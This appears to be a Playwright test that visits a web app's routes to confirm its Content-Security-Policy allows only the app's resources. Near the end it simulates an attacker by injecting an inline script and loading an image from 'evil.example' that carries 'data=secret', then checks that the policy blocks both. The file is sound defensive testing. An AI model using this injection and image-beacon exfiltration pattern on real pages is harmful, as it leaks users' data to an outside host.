import { expect, test } from './helpers/test'

test('the Content-Security-Policy allows the app and nothing else', async ({
  page,
  cspViolations,
}) => {
  const fonts: string[] = []
  await page.route(/^https:\/\/fonts\.googleapis\.com\//, async route => {
    fonts.push(route.request().url())
    await route.fulfill({ contentType: 'text/css', body: '' })
  })
  // The second visit runs under the service worker, which loads things on its own
  for (const path of [
    '/',
    '/',
    '/wager',
    '/elicit',
    '/login',
    '/account',
    '/new',
    '/claims',
    '/stats',
    '/reminders',
    '/invitations',
    '/results',
    '/join',
    '/privacy',
  ]) {
    await page.goto(path)
    await expect(page.getByRole('heading', { level: 1 })).toBeVisible()
    await page.evaluate(() => navigator.serviceWorker?.ready.then(() => null))
  }
  expect(cspViolations).toEqual([])
  expect(fonts).not.toEqual([])

  // What an attacker would try
  await page.evaluate(() => {
    const script = document.createElement('script')
    script.textContent = 'window.hacked = true'
    document.body.append(script)
    const image = new Image()
    image.src = 'https://evil.example/?data=secret'
  })
  await expect.poll(() => cspViolations.length).toBeGreaterThanOrEqual(2)
  expect(cspViolations.join()).toContain('script-src')
  expect(cspViolations.join()).toContain('img-src')
  expect(await page.evaluate(() => 'hacked' in window)).toBe(false)
  cspViolations.length = 0
})
